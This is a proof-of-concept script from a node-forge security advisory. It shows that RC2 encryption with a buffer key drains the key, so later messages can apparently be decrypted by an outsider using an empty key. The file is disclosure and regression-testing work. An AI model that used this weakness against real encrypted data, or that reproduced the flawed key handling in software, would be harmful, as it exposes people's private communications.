// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-5gg3-2xj6-mvj6
//
// @notzenco
//
// Regression tests: tests/unit/rc2.js.
//
// Run: node tests/pocs/ghsa-5gg3-2xj6-mvj6.js

const forge = require(process.argv[2] || '../../lib/index.js');
const { createBuffer } = forge.util;

function encrypt(key, iv, text) {
  const c = forge.rc2.createEncryptionCipher(key);
  c.start(iv); c.update(createBuffer(text)); c.finish();
  return c.output.getBytes();
}
function decrypt(key, iv, data) {
  const c = forge.rc2.createDecryptionCipher(key);
  c.start(iv); c.update(createBuffer(data));
  return c.finish() ? c.output.getBytes() : 'failed';
}

const secret = forge.random.getBytesSync(16);
const alice = createBuffer(secret), bob = createBuffer(secret); // each side keeps its key in a buffer
for (let i = 1; i <= 3; i++) {
  const iv = forge.random.getBytesSync(8), data = encrypt(alice, iv, 'message ' + i);
  const outsider = decrypt('', iv, data) === 'message ' + i ? 'message ' + i : 'cannot read it';
  console.log(`message ${i} | Bob: ${decrypt(bob, iv, data)} | outsider with an empty key: ${outsider} | key length: ${alice.length()}`);
}
